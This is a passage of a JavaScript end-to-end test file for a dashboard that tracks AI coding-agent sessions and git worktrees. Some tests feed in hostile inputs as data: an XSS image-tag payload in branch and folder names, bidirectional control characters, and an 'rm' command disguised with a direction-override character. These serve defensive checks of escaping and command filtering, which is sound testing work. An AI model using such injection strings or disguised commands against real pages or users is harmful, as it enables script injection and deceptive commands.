  // The clipboard is stood in for, so what was copied can be read and a refusal made
  const clipboard = () => run(`window.__clip = []; window.__refuse = false; Object.defineProperty(navigator, 'clipboard', { configurable: true, value: { writeText: t => __refuse ? Promise.reject(new Error('no')) : (__clip.push(t), Promise.resolve()) } })`)
  const copied = () => run(`__clip.splice(0).join(' ')`)
  const demoTrees = () => showcaseTrees(office(12).now)
  const tree = id => `#items .tree[data-id=${id}]`, button = id => tree(id) + ' [data-role=remove]'
  const reply = async (id, status, command = '') => { await post({ command: { id, status, command } }); await run('__step(3)') }
  const start = async () => { await open('#virtual'); await run('__step(2)'); await recordRequests(); await clipboard(); await post(office(12)); await run('__step(30)'); await sent() }
  const listTrees = async (data = demoTrees()) => { await post({ worktrees: data }); await run('__step(3)') }
  await size(1400, 900); await start()
  await post(office(12)); await run('__step(5); __timers()'); check('nothing is read while the tab is closed', !(await sent()).includes('Worktrees'))
  await click(tab); check('opening the tab asks for the worktrees', (await sent()) === '{"readWorktrees":false}' && await text('#items .empty') === 'Reading the worktrees…')
  const order = demoTrees(); order.rows.reverse(); order.left = 3; await listTrees(order)
  check('the ones you can act on come first, grouped by project', await rows() === 't4,t3,t2,t1,t5' && await run(`[...document.querySelectorAll('#items .project')].map(p => p.textContent).join()`) === 'shop,docs-site')
  const about = id => run(`document.querySelector('${tree(id)}').getAttribute('aria-label')`)
  check('each verdict is said in plain words', await about('t1') === 'shop, branch main, Main folder' && await about('t2') === 'shop-cart, branch feat/cart-api, In use' && await about('t3') === 'shop-login, branch fix/login-redirect, Has work, 3 changed files, 2 commits on no remote, a .env file. The commits stay on the branch' && await about('t4') === 'shop-search, branch feat/faster-search, Nothing to lose, The branch stays' && await about('t5') === "docs-links, Can't tell, It has commits that may be on no branch, it has 4 ignored files that may matter")
  check('the tab says when it read, what it cannot see and how many are left out', /^Read now ago|^Read just now\. A terminal or dev server without a chat is not seen as "in use"\. 3 worktrees are not listed\.$/.test(await text('#items .read')))
  check('only a worktree with nothing to lose offers its command', await run(`[...document.querySelectorAll('#items [data-role=remove]')].map(b => b.closest('.tree').dataset.id).join()`) === 't4')
  const doubts = ['git', 'slow', 'missing', 'locked', 'detached', 'operation', 'shallow', 'partial', 'submodule', 'hidden-edits', 'nested', 'no-remote', 'ignored', 'chats', 'path']
  const doubted = demoTrees(); doubted.rows[4].doubts = doubts; doubted.rows[4].work.ignored = 0; await listTrees(doubted)
  const said = (await text(tree('t5') + ' .what')).toLowerCase().split(', ')
  check('every doubt has its own words', said.length === doubts.length && new Set(said).size === doubts.length && !said.includes('something could not be checked'))
  await run('__step(120, 1000); __timers()'); await post(office(12)); await run('__step(3)')
  check('nothing asks again on its own', (await sent()) === '')
  await click(tab); await click(tab); check('opening it again asks again', (await sent()) === '{"readWorktrees":false}')
  await listTrees(); await click('#items .bar .act'); await run(`document.querySelector('#items .bar .act').click()`)
  check('Check again reads afresh, once', (await sent()) === '{"readWorktrees":true}' && await text('#items .bar .act') === 'Reading…' && await rows() !== '')
  await listTrees({ error: 'git is <b>gone</b>' }); check('a failed reading says so, as text', await text('#items .empty') === 'Could not read the worktrees: git is <b>gone</b>' && await rows() === '')
  await listTrees({ at: 0, left: 0, rows: [] }); check('an empty reading says so', (await text('#items .empty')).startsWith('No worktrees found'))
  const paseo = demoTrees(); paseo.rows[3].remove = 'paseo'; await listTrees(paseo)
  check('one Paseo owns says to archive it there, with no command', await text(tree('t4') + ' .hint') === 'Archive it in Paseo' && await run(`!document.querySelector('#items [data-role=remove]')`))
  // Text from the server
  const hostile = demoTrees(), bad = '<img src=x onerror=window.__ran=1>\u202e\u0007\u2066x'
  Object.assign(hostile.rows[3], { folder: bad, branch: bad, project: bad, chats: [{ person: 'p1', name: bad, agentId: 'agent-1' }] }); await listTrees(hostile)
  const clean = '<img src=x onerror=window.__ran=1>x'
  check('a branch that looks like markup stays text', await text(tree('t4') + ' .branch') === 'Branch ' + clean && await run(`!document.querySelector('#items img') && !window.__ran`))
  check('and control and direction characters are stripped', await run(`!/[\\u0000-\\u001f\\u061c\\u200e\\u200f\\u202a-\\u202e\\u2066-\\u2069]/.test([...document.querySelectorAll('#items .tree, #items .project')].map(e => e.textContent + (e.querySelector('b')?.title || '') + (e.getAttribute('aria-label') || '')).join(''))`))
  await sent(); await click(tree('t4') + ' [data-role=chat0]'); check('whoever is there leads to their chat', (await sent()) === '{"open":"agent-1"}')
  const pausedTrees = demoTrees(); pausedTrees.rows[1].chats = [{ person: '', name: 'Paused agent', agentId: 'agent-paused' }, { person: '', name: 'Paused too', agentId: '' }]; await listTrees(pausedTrees); await sent()
  check('a paused agent with no desk is named', await text(tree('t2') + ' .who') === 'Paused agentPaused too1 chat not shown here' && await run(`document.querySelectorAll('${tree('t2')} [data-role^=chat]').length`) === 1)
  await click(tree('t2') + ' [data-role=chat0]'); check('and its chat opens', (await sent()) === '{"open":"agent-paused"}')
  await listTrees(); await click(tree('t3') + ' [data-role=pr]'); check('and the pull request opens', (await sent()) === '{"url":"https://github.com/demo/demo/pull/103"}')
  // The command
  const command = "git -C '/demo/shop' worktree remove '/demo/shop-search'"
  await click(button('t4')); await run(`document.querySelector('${button('t4')}').click()`)
  check('the server is asked first, and once', (await sent()) === '{"removeCommand":"t4"}' && await text(button('t4')) === 'Reading it again…' && await copied() === '' && await run(`!document.querySelector('#items code')`))
  const top = () => run(`document.querySelector('${button('t4')}').getBoundingClientRect().top`), was = await top()
  await reply('t4', 'ready', command)
  check('the button stays where it was clicked', await top() === was)
  check('ready shows the command in the row and copies it', await text(tree('t4') + ' code') === command && await copied() === command && await text(button('t4')) === 'Copied')
  check('and says the office does not run it', (await text(tree('t4') + ' .state')).includes('The office never runs it') && await text('#told') === 'Command copied')
  await listTrees(); check('a new reading drops the old command', await run(`!document.querySelector('#items code')`))
  await run('__refuse = true'); await click(button('t4')); await reply('t4', 'ready', command)
  check('a refused copy leaves the command and a Copy button', await text(tree('t4') + ' code') === command && await copied() === '' && await text(button('t4')) === 'Copy')
  await run('__refuse = false'); await sent(); await click(button('t4'))
  check('the second click copies and asks nothing', await copied() === command && await text(button('t4')) === 'Copied' && (await sent()) === '')
  await listTrees(); await click(button('t4')); await reply('t4', 'ready', 'rm \u202e x')
  check('a command that would not read as it runs is not offered', await run(`!document.querySelector('#items code')`) && await copied() === '' && await text(tree('t4') + ' .state') === 'Could not make the command. Try again')
  await sent(); await click(button('t4')); check('a failed one can be tried again', (await sent()) === '{"removeCommand":"t4"}')
  await reply('t4', 'failed'); await reply('t4', 'ready', command); check('an answer nobody is waiting for is dropped', await run(`!document.querySelector('#items code')`) && await copied() === '')
  await click(button('t4')); await listTrees(); await reply('t4', 'ready', command); check('and so is one for an earlier reading', await run(`!document.querySelector('#items code')`) && await copied() === '')
  await click(button('t4')); await sent(); await reply('t4', 'changed')
  check('a changed one says so and reads again', (await sent()) === '{"readWorktrees":true}' && (await text(tree('t4') + ' .state')).startsWith('It changed since it was read') && await copied() === '')
  const changed = demoTrees(); Object.assign(changed.rows[3], { verdict: 'work', remove: 'none', work: { changed: 1, unpushed: 0, stashes: 0, env: 0, ignored: 0 } }); await listTrees(changed)
  check('and keeps the rows in their places', await rows() === 't4,t3,t2,t1,t5' && await text(tree('t4') + ' .what') === '1 changed file' && (await text(tree('t4') + ' .state')).includes('new reading'))
  await click('#items .bar .act'); await listTrees(changed); check('Check again sorts them', await rows() === 't3,t4,t2,t1,t5')
  // A click just after the rows moved was aimed elsewhere
  await run('__step(30)'); await listTrees(); await sent()
  await run(`document.querySelector('${button('t4')}').dispatchEvent(new MouseEvent('click', { detail: 1, bubbles: true }))`)
  check('no command is asked for by a row that just moved', (await sent()) === '')
  // Keyboard
  await run(`document.querySelector('${button('t4')}').focus()`); await send('Input.dispatchKeyEvent', { type: 'keyDown', key: 'Enter', code: 'Enter', windowsVirtualKeyCode: 13, text: '\r' }); await send('Input.dispatchKeyEvent', { type: 'keyUp', key: 'Enter', code: 'Enter' }); await run('__step(5)')
  check('by keyboard the command is asked for and the focus stays', (await sent()) === '{"removeCommand":"t4"}' && await run(`document.activeElement.dataset.role === 'remove'`))
  await reply('t4', 'ready', command); check('also once it is shown', await run(`document.activeElement.dataset.role === 'remove'`) && await run(`document.querySelector('${tree('t4')}').tabIndex === 0`))
  await copied(); await post({ error: 'the plugin stopped' }); await run('__step(3)'); await listTrees(); await sent()
  await run('__step(30)'); await click(button('t4'))
  check('an office that lost touch asks for nothing', (await sent()) === '' && await run(`document.querySelector('#items .bar .act').disabled`))
  // Out of sight
  await start(); await click(tab); await listTrees(); await click(button('t4'))
  await run(`Object.defineProperty(document, 'hidden', { configurable: true, get: () => true }); document.dispatchEvent(new Event('visibilitychange'))`); await sent()
  await reply('t4', 'changed'); check('a hidden page reads nothing', (await sent()) === '' && (await text(tree('t4') + ' .state')).includes('Press Check again'))
  await start(); await click(tab); await listTrees(); await click(button('t4')); await click(tab); await reply('t4', 'ready', command)
  check('a folded panel copies nothing by itself', await copied() === '')
  // The demo
  await start(); await post(office(0)); await run('__step(3)'); await click('#items .act'); await run('__step(10)'); await sent(); await click(tab)
  check('the demo shows one row of each verdict and sends nothing', await run(`[...document.querySelectorAll('#items .tree em')].map(e => e.textContent).sort().join()`) === "Can't tell,Has work,In use,Main folder,Nothing to lose" && (await sent()) === '')
  await run('__step(30)'); await click(button('t4')); await click('#items .bar .act')
  check('not even for a command', (await sent()) === '' && await run(`!document.querySelector('#items code')`) && await text('#demo span') === 'Nothing is sent in a demo')
  await listTrees({ at: 0, left: 0, rows: [] }); check('and takes no real reading', await rows() !== '')
  // Branches on people
  const people = () => {
    const d = { ...projects(), isList: false }
    d.people[2].checkout = { branch: 'fix/\u202etax', folder: 'docs-site', isLinked: true }; d.people[2].place = { app: 'Terminal', folder: 'docs-site' }
    d.people[3].checkout = { branch: '', folder: 'shop', isLinked: false }
    d.home[0].checkout = { branch: 'docs/notes', folder: 'docs-notes', isLinked: true }
    return d
  }
  await start(); await post(people()); await run('__step(10)'); await click('#tabs [data-tab=team]')
  const where = id => text(`#list [data-id=${id}] i`)
  check('a team row names the branch and a linked folder', await where('p1') === 'branch feat/cart-api · worktree shop-cart' && await where('p0') === 'branch main' && await where('gone') === 'branch docs/notes · worktree docs-notes')
  check('and an empty branch says nothing', await where('p3') === '' && await run(`document.querySelector('#list [data-id=p3] i').hidden`))
  await click('#list [data-id=p2]'); check('the card does not name a folder twice', await text('#card .branch') === 'branch fix/tax' && await text('#card .role') === 'executor · sonnet-5-6 · Terminal · docs-site')
  await click('#card .close'); await click('#list [data-id=gone]'); check('somebody who went home keeps their branch', await text('#card .branch') === 'branch docs/notes · worktree docs-notes')
  await click('#card .close'); await click('#switch'); await run('__step(5)')
  const at = id => text(`#groups [data-id=${id}] .at`), seen = () => run(`[...document.querySelectorAll('#groups li:not([hidden]) > button')].map(b => b.dataset.id).join()`)
  const filter = words => run(`{ const f = document.querySelector('#find'); f.value = ${JSON.stringify(words)}; f.dispatchEvent(new Event('input')) }`)
  check('a list row names it too, and says it', await at('p1') === 'feat/cart-api · shop-cart' && await at('gone') === 'docs/notes · docs-notes' && (await run(`document.querySelector('#groups [data-id=p1]').getAttribute('aria-label')`)).endsWith('branch feat/cart-api · worktree shop-cart'))
  await filter('cart-api'); check('the filter looks at the branch', await seen() === 'p1')
  await filter('docs-notes'); check('and at a linked folder', await seen() === 'gone')
  await filter(''); await size(400, 800); await run('__step(5); window.__painted()')
  check('on a phone the role gives way to the branch', await run(`(() => { const e = document.querySelector('#groups [data-id=p1] .at'); return e.clientWidth >= 80 && e.clientWidth > 4 * e.previousElementSibling.clientWidth })()`))
  await size(1400, 900)
  // Widths: every tab and count in sight, nothing sideways
  const fits = () => run(`(() => { const side = document.querySelector('#side').getBoundingClientRect(); return [...document.querySelectorAll('#tabs button:not([hidden])')].every(b => { const r = b.getBoundingClientRect(), n = b.querySelector('span'); return r.left >= side.left && r.right <= side.right && b.scrollWidth <= b.clientWidth && (!n || n.hidden || n.getBoundingClientRect().right <= r.right + .5) }) && document.querySelector('#body').scrollWidth <= document.querySelector('#body').clientWidth })()`)
  const busy = () => { const d = office(12); while (d.needs.length < 104) d.needs.push({ ...d.needs[0], id: 'x' + d.needs.length }); return d }
  for (const [width, height, name] of [[1400, 900, 'wide'], [400, 800, 'narrow'], [800, 500, 'short']]) {
    await size(width, height); await start(); await post(busy()); await run('__step(600)'); await click(tab); const data = demoTrees(); data.left = 2; data.rows[2].folder = 'shop-login-with-a-very-long-folder-name-that-goes-on'; data.rows[2].branch = 'fix/' + 'very-long-branch-name-'.repeat(4); await listTrees(data)
    await run('__step(30)'); await click(button('t4')); await reply('t4', 'ready', command); await run('__step(10)')
    check(`the tabs and rows fit at ${width}px`, await fits()); await shot('trees-' + name)
    await run(`document.querySelector('#body').scrollTop = 9999; __step(3)`); await shot('trees-' + name + '-end')
  }
  // Read against the ground behind it, as WCAG counts contrast
  const contrast = await run(`(() => { const light = c => c.match(/[\\d.]+/g).slice(0, 3).map(v => v / 255).map(v => v <= .04045 ? v / 12.92 : ((v + .055) / 1.055) ** 2.4).reduce((n, v, i) => n + v * [.2126, .7152, .0722][i], 0)
    const ground = e => { for (; e; e = e.parentElement) { const c = getComputedStyle(e).backgroundColor; if (c !== 'rgba(0, 0, 0, 0)') return c } return 'rgb(255, 253, 248)' }
    return Math.min(...[...document.querySelectorAll('#items em, #items .branch, #items .read, #items .what, #items .state, #items code, #items .project, #items .check, #items .who .go')].map(e => { const [a, b] = [light(getComputedStyle(e).color), light(ground(e))]; return (Math.max(a, b) + .05) / (Math.min(a, b) + .05) })) })()`)
  check(`the tab is readable (${contrast.toFixed(1)}:1)`, contrast >= 4.5)

  for (const [width, height, name] of [[1400, 900, 'wide'], [400, 800, 'narrow']]) {
    await size(width, height); await start(); await post(projects()); await click('#switch'); await run('__step(10)'); await shot('branches-list-' + name)
    await click('#groups [data-id=p1]'); await run('__step(10)'); await shot('branches-card-' + name)
  }
  await size(1400, 900)
}

// The plain list: what it draws, how it is driven by keys, and that rows never move under you
async function checkList(check) {
  const sent = async () => { await delivered(); return run(`__sent.splice(0).join(' ')`) }
  const key = async (name, code = '', text) => { await send('Input.dispatchKeyEvent', { type: 'keyDown', key: name, code, text }); await run('__step(3)'); await send('Input.dispatchKeyEvent', { type: 'keyUp', key: name, code }) }
  const rows = () => run(`[...document.querySelectorAll('#groups button')].map(b => b.dataset.id).join()`), focused = () => run(`document.activeElement.closest('#groups button')?.dataset.id || document.activeElement.id || document.activeElement.tagName`)
  const isListed = () => run(`document.body.classList.contains('listed') && !document.querySelector('#rows').hidden`), isCardOpen = () => run(`!document.querySelector('#card').hidden`), name = () => run(`document.querySelector('#card h2').textContent`)
  // The demo requests name a cart too
  const listed = () => { const d = projects(); return { ...d, people: d.people.map(p => ({ ...p, recall: null })), isList: true } }
  await send('Emulation.setDeviceMetricsOverride', { width: 1400, height: 900, deviceScaleFactor: 1, mobile: false })
  await visit('file://' + await hooked() + '?list#virtual'); await run('__step(2)')
  await post(listed()); await run('__n.draws = 0; __step(90)')
  check('a remembered list view draws nothing and builds no room or people', await isListed() && await run('__n.draws === 0 && !__office.office.room && !__office.workers.size && !document.querySelectorAll(\'button.tag:not(.you):not(.nabil)\').length'))
  await open('#virtual'); await run('__step(2)'); await recordRequests(); await post(listed()); await run('__step(10)'); await sent()
  check('the page takes no focus on load or on a reading', await focused() === 'BODY' && (await post(listed()), await focused()) === 'BODY')
  check('the list replaces the view and hides the Team tab', await run(`getComputedStyle(document.querySelector('#view')).visibility === 'hidden' && document.querySelector('#tabs [data-tab=team]').hidden`))
  check('rows are grouped by project, the most urgent first, the lead above the team and home last', await rows() === 'p0,p3,p4,p5,p7,p6,p1,p2,p8,p9,p10,p11,gone' && await run(`[...document.querySelectorAll('#groups h2')].map(h => h.textContent).join() === 'shop,payments,docs-site'`))
  check('a row is read out as name, state, time and task', await run(`document.querySelector('#groups [data-id=p3]').getAttribute('aria-label') === 'Opus Architect, needs you, 11 minutes, Review the data model, branch main'`))
  check('the list says nothing is out of order', await run(`document.querySelector('#sort').hidden`))
  await key('j'); check('J goes to the first row', await focused() === 'p0')
  await key('j'); await key('j'); await key('k'); check('J and K step through the rows', await focused() === 'p3')
  await key('ت', 'KeyJ'); check('J works with an Arabic layout', await focused() === 'p4')
  await key('ن', 'KeyK'); check('and so does K', await focused() === 'p3')
  await sent(); await key('Enter'); check('Enter opens the chat', (await sent()) === '{"open":"agent-3"}' && !await isCardOpen())
  await key('j'); await key('Enter'); check('and without one the card', (await sent()) === '' && await isCardOpen() && await name() === 'Sonnet Tester')
  await key('Escape'); check('Esc closes the card', !await isCardOpen())
  await run(`document.querySelector('#groups [data-id=p3]').focus()`); await key(' ', 'Space', ' ')
  check('Space opens the card and the focus stays on the row', await isCardOpen() && await name() === 'Opus Architect' && await focused() === 'p3' && await run(`document.querySelector('#groups [data-id=p3]').getAttribute('aria-current') === 'true'`))
  await key('j'); check('J then changes the card', await name() === 'Sonnet Tester' && await focused() === 'p4')
  await key(' ', 'Space', ' '); check('Space closes it again', !await isCardOpen() && await focused() === 'p4')
  check('arrows are left to scroll the list', await run(`dispatchEvent(new KeyboardEvent('keydown', { key: 'ArrowDown', code: 'ArrowDown', cancelable: true }))`))
  await key('n'); check('N still steps through the needs', await run(`document.activeElement.dataset.person`) === 'p3')
  await key('t'); check('T goes to the list', await focused() === 'p0')
  await key('/', 'Slash'); check('/ goes to the filter without typing a slash', await focused() === 'find' && await run(`document.querySelector('#find').value`) === '')
  const type = async chars => { for (const ch of chars) await key(ch, '', ch) }
  const seen = () => run(`[...document.querySelectorAll('#groups li:not([hidden]) > button')].filter(b => b.offsetParent).map(b => b.dataset.id).join()`)
  await type('cart'); check('the filter looks at the task, and keys typed there are text', await seen() === 'p1,p9' && await run(`document.querySelector('#find').value === 'cart' && document.querySelector('#found').textContent === '2 shown'`) && await isListed())
  await key('Escape'); check('Esc leaves the filter', await focused() !== 'find' && await run(`document.querySelector('#find').value`) === '' && (await seen()).split(',').length === 13)
  await key('ظ', 'Slash'); check('/ works with an Arabic layout', await focused() === 'find')
  await type('payments'); check('the filter looks at the project', await seen() === 'p8,p9,p10,p11')
  await key('Enter'); check('Enter goes to what it found', await focused() === 'p8')
  await key('Escape'); await run(`document.activeElement.blur(); document.querySelector('#find').value = 'stuck'; document.querySelector('#find').dispatchEvent(new Event('input'))`)
  check('the filter looks at the state', await seen() === 'p9')
  await run(`document.querySelector('#find').value = 'zzz'; document.querySelector('#find').dispatchEvent(new Event('input'))`)
  check('nobody matching says so', await run(`document.querySelector('#nobody').textContent.startsWith('Nobody matches')`)); await key('Escape')
  await run(`document.querySelector('[data-id=n7] input').focus()`); await type('vj'); check('typing v in a reply box stays text', await run(`document.querySelector('[data-id=n7] input').value`) === 'vj' && await isListed())
  await run(`document.querySelector('#find').value = 'cart'; document.querySelector('[data-id=n7] input').focus()`); await key('Escape')
  check('Esc in a reply box only leaves the box, filtered or not', await focused() !== 'INPUT' && await run(`document.querySelector('#find').value`) === 'cart')
  await key('Escape'); await run(`document.activeElement.blur()`)
  // Rows stay put under the pointer and under the focus
  const top = id => run(`document.querySelector('#groups [data-id=${id}]').getBoundingClientRect().top`)
  const longer = () => { const d = listed(); d.people[11].status = 'waiting'; d.needs.push({ ...d.needs[0], id: 'late', person: 'p11', at: d.now - 3600000 }); return d }
  const box = await run(`(() => { const r = document.querySelector('#groups [data-id=p9]').getBoundingClientRect(); return [r.x + 100, r.y + r.height / 2] })()`)
  await send('Input.dispatchMouseEvent', { type: 'mouseMoved', x: box[0], y: box[1] })
  const was = await top('p9'); await post(longer()); await run('__step(5)')
  check('a row under the pointer keeps its place when a longer wait arrives', await top('p9') === was && await rows() === 'p0,p3,p4,p5,p7,p6,p1,p2,p8,p9,p10,p11,gone')
  check('the count and a button say there is something new', await run(`document.querySelector('#tabs [data-tab=needs] span').textContent === '8' && !document.querySelector('#sort').hidden && document.querySelector('#groups [data-id=p11] em').textContent === 'Needs you'`))
  await send('Input.dispatchMouseEvent', { type: 'mouseMoved', x: 1, y: 899 }); await post(longer()); await run('__step(5)')
  check('once the pointer leaves, the next reading sorts', (await rows()).startsWith('p8,p11,') && await run(`document.querySelector('#sort').hidden`))
  await post(listed()); await run(`document.querySelector('#groups [data-id=p9]').focus()`); const held = await top('p9')
  const changed = longer(); changed.people = changed.people.filter(p => p.id !== 'p1'); changed.people.push({ ...changed.people[1], id: 'fresh', name: 'Newcomer', session: 'p0' }, { ...changed.people[1], id: 'other', name: 'Other one', lead: true, session: 'zed' })
  await post(changed); await run('__step(5)')
  check('nor under the focus, and new rows do not push it down', await top('p9') === held && await focused() === 'p9' && (await rows()).endsWith('gone,fresh,other'))
  check('a row that went stays, greyed, as Gone', await run(`document.querySelector('#groups [data-id=p1] em').textContent === 'Gone' && document.querySelector('#groups [data-id=p1]').getAttribute('aria-disabled') === 'true'`))
  await run(`document.querySelector('#sort').click(); __step(5)`)
  check('Sort now sorts, and drops the gone', (await rows()).startsWith('p8,p11,') && !(await rows()).includes('p1,') && await run(`document.querySelector('#sort').hidden`))
  // Switching, and what is kept
  await run(`document.activeElement.blur()`); await post(listed()); await sent(); await key('v'); await run('__step(30)')
  check('V goes back to the office and keeps that', !await isListed() && (await sent()) === '{"remember":{"isList":false}}' && await run(`document.querySelectorAll('button.tag:not(.you):not(.nabil)').length === 12 && document.querySelector('.tag.nabil small').hidden`))
  await run('__n.draws = 0; __step(30)'); check('and the office is drawn again', await run('__n.draws') > 0)
  await post(listed()); check('a later reading does not undo your choice', !await isListed())
  await key('ر', 'KeyV'); check('V works with an Arabic layout', await isListed() && (await sent()) === '{"remember":{"isList":true}}')
  await run('__n.draws = 0; __step(30)'); check('and nothing is drawn again', await run('__n.draws') === 0)
  await run(`document.querySelector('#switch').click(); __step(5)`); await sent(); await run(`document.querySelector('#switch').click(); __step(5)`)
  check('a visible button does the same', await isListed() && (await sent()) === '{"remember":{"isList":true}}' && await run(`document.querySelector('#switch').textContent === 'Office'`))
  await post({ ...office(0), isList: true }); await run('__step(5)')
  check('an empty list says what to do', await run(`document.querySelector('#nobody').textContent.startsWith('No Claude Code or Codex sessions yet') && !!document.querySelector('#nobody .act')`))
  await run(`document.querySelector('#nobody .act').click(); __step(5)`); await sent(); await key('v'); await key('v')
  check('a demo keeps nothing', (await sent()) === '' && await run(`!document.querySelector('#demo').hidden`))
  await send('Emulation.setDeviceMetricsOverride', { width: 400, height: 800, deviceScaleFactor: 1, mobile: false })
  await open('#virtual'); await run('__step(2)'); await post(listed()); await run('__step(5)')
  const counts = () => run(`document.querySelector('#counts').textContent`), fail = message => run(`dispatchEvent(new ErrorEvent('error', { message: ${JSON.stringify(message)} }))`)
  const before = await counts(); await fail('ResizeObserver loop completed with undelivered notifications.'); check('a resize notice from the browser is not shown as a crash', await counts() === before)
  await fail('Uncaught Error: broken'); check('a real one is', await counts() === 'The 3D view could not start: Uncaught Error: broken'); await run(`document.querySelector('#counts').textContent = ${JSON.stringify('')}`)
  check('on a phone the panel starts folded to its tabs', await run(`document.querySelector('#body').hidden`))
  check('and the list sits between the header and the tabs', await run(`(() => { const [h, r, s] = ['#head', '#rows', '#side'].map(q => document.querySelector(q).getBoundingClientRect()); return h.bottom <= r.top && r.bottom <= s.top && r.height > 300 && document.documentElement.scrollWidth <= 400 })()`))
  await send('Emulation.setDeviceMetricsOverride', { width: 1400, height: 900, deviceScaleFactor: 2, mobile: false })
}

// Under the name of somebody busy: the job of a teammate, the step of a lead, and nothing over anybody else
async function checkWork(check) {
  const size = (width, height) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 1, mobile: false })
  const line = name => run(`(() => { const t = [...document.querySelectorAll('button.tag')].find(t => t.firstChild.textContent === ${JSON.stringify(name)}), s = t.children[1]; return s.hidden ? '' : s.textContent })()`)
  const step = { kind: 'code', text: 'Fix the login redirect', at: office(1).now, id: 'a', state: 'running' }, d = office(12), long = 'Research how other shops round the tax on an order'
  d.needs = []; for (const p of d.people) Object.assign(p, { blocker: null, isMaybeWaiting: false, proof: null, stopped: null, status: 'working', now: step, lastAction: step, task: 'Write the tax tests' })
  Object.assign(d.people[0], { lead: true, task: 'Demo shop' }); Object.assign(d.people[1], { lead: false, task: long }); Object.assign(d.people[2], { lead: false, task: 'No task description' })
  Object.assign(d.people[3], { lead: false, status: 'idle', now: null }); Object.assign(d.people[4], { lead: false, status: 'thinking', now: null }); Object.assign(d.people[5], { lead: false, blocker: { kind: 'stuck', since: d.now - 12 * 60000 } })
  for (const [width, height, name] of [[1400, 900, 'wide'], [400, 800, 'narrow']]) {
    await size(width, height); await open('#virtual'); await run('__step(2)'); await post(d); await run('__step(300)')
    fs.writeFileSync(path.join(out, `work-${name}.png`), Buffer.from((await send('Page.captureScreenshot', { format: 'png' })).data, 'base64'))
    check(`a work line stays one short line at ${width}px`, await run(`[...document.querySelectorAll('.tag[data-blocker=work] small')].every(s => s.offsetWidth <= 140 && s.offsetHeight < 20)`))
  }
  check('a teammate says its job, a lead or somebody without a job the step', await line('Worker 1') === long && await line('Worker 0') === step.text && await line('Worker 2') === step.text && await line('Worker 4') === 'Write the tax tests')
  check('somebody on a break says nothing, and being stuck comes first', await line('Worker 3') === '' && (await line('Worker 5')).startsWith('Stuck'))
  await size(1400, 900)
}

// Steps are drawn over the head, on the card and in the list; nobody else gets a bar
async function checkProgress(check) {
  const size = (width, height) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 1, mobile: false })
  const shot = async name => (await sleep(300), fs.writeFileSync(path.join(out, name + '.png'), Buffer.from((await send('Page.captureScreenshot', { format: 'png' })).data, 'base64')))
  const step = { kind: 'code', text: 'Editing cart.ts', at: office(1).now, id: 'a', state: 'running' }, d = office(12), min = n => n * 60000
  d.needs = []; for (const p of d.people) Object.assign(p, { blocker: null, proof: null, status: 'working', now: step, lastAction: step, task: 'Write the tax tests' })
  const give = (i, steps, extra = {}) => Object.assign(d.people[i], { steps: { text: 'Test the cart', left: null, ...steps }, ...extra })
  give(0, { done: 2, total: 5, left: { min: min(8), max: min(20) } }, { lead: true }); give(1, { done: 0, total: 3 })
  give(2, { done: 4, total: 4 }, { status: 'done', now: null }); give(3, { done: 1, total: 4 }, { status: 'done', now: null })
  give(4, { done: 1, total: 4, left: { min: min(1), max: min(3) } }, { status: 'waiting', blocker: { kind: 'you', text: 'Answer', since: d.now } }); give(5, { done: 1, total: 20, left: { min: min(95), max: min(200) } })
  const tag = name => run(`(() => { const t = [...document.querySelectorAll('button.tag')].find(t => t.firstChild.textContent === '${name}'), b = t.children[2]; return t.children[1].textContent + ' | ' + (b.hidden ? 'no bar' : [b.offsetHeight > 0, b.style.getPropertyValue('--d'), b.style.getPropertyValue('--n')].join()) })()`)
  const card = async i => { await run(`document.querySelector('#list [data-id=p${i}]').click(); __step(5)`); return run(`(() => { const b = document.querySelector('#card .progress'); return b.hidden ? '' : [...b.querySelectorAll('b, span, small')].filter(e => !e.hidden).map(e => e.textContent).join(' | ') + ' | ' + b.children[1].getAttribute('aria-valuenow') })()`) }
  for (const [width, height, name] of [[1400, 900, 'wide'], [400, 800, 'narrow']]) {
    await size(width, height); await open('#virtual'); await run('__step(2)'); await post(d); await run('__step(300)'); await shot('progress-' + name)
    await card(0); await shot('progress-card-' + name); await run(`document.querySelector('#card .close').click()`)
  }
  check('a lead shows its step and a teammate its job, with a bar', await tag('Worker 0') === '3/5 · Test the cart | true,2,5' && await tag('Worker 1') === '1/3 · Write the tax tests | true,0,3')
  check('nobody without steps has a bar, nor somebody who is done', (await tag('Worker 6')).endsWith('| no bar') && (await tag('Worker 2')).endsWith('| no bar'))
  check('somebody waiting for you keeps the bar under it', await tag('Worker 4') === 'Needs you | true,1,4')
  check('the card says the step and a range', await card(0) === 'Step 3 of 5 | about 8–20 min left at this pace | Test the cart | 2')
  check('what was not reached is never counted', await card(2) === '4 of 4 steps done |  | 4' && await card(3) === '1 of 4 steps done |  | 1')
  check('no time runs while it waits for you', await card(4) === 'Step 2 of 4 | waiting for you | Test the cart | 1')
  check('long ones are in hours', (await card(5)).includes('about 2–3 h left')); check('and somebody without steps has none on the card', await card(6) === '')
  await run(`document.querySelector('#card .close').click(); document.querySelector('#switch').click(); __step(5)`)
  const row = i => run(`(() => { const b = document.querySelector('#groups [data-id=p${i}]'); return b.querySelector('.does').textContent + ' | ' + !b.querySelector('.steps').hidden + ' | ' + b.getAttribute('aria-label') })()`)
  const lead = await row(0); check('the list says it first, and aloud', lead.startsWith('Step 3 of 5, about 8–20 min left · ') && lead.includes('| true |') && lead.includes(', Step 3 of 5, about 8–20 min left,') && (await row(6)).includes('| false |')); await shot('progress-list')
  await run(`document.querySelector('#switch').click()`); await size(1400, 900)
}

// Minimized, the panel is one line with the counts, and it starts that way the next time
async function checkFold(check, { click, sent, press }) {
  const size = (width, height) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 1, mobile: false })
  const shot = async name => (await sleep(300), fs.writeFileSync(path.join(out, name + '.png'), Buffer.from((await send('Page.captureScreenshot', { format: 'png' })).data, 'base64')))
  const start = async (data = {}) => { await open('#virtual'); await run('__step(2)'); await recordRequests(); await post({ ...office(12), ...data }); await run('__step(300)'); await sent() }
  const look = () => run(`(() => { const side = document.querySelector('#side').getBoundingClientRect(), f = document.querySelector('#fold'), r = f.getBoundingClientRect(); return { height: side.height, isIn: side.left >= 0 && side.right <= innerWidth && side.bottom <= innerHeight && r.right <= side.right && r.width >= 22, says: f.getAttribute('aria-label') + ' ' + f.getAttribute('aria-expanded'), tabs: [...document.querySelectorAll('#tabs button')].filter(b => b.offsetParent).map(b => b.dataset.tab).join() } })()`)
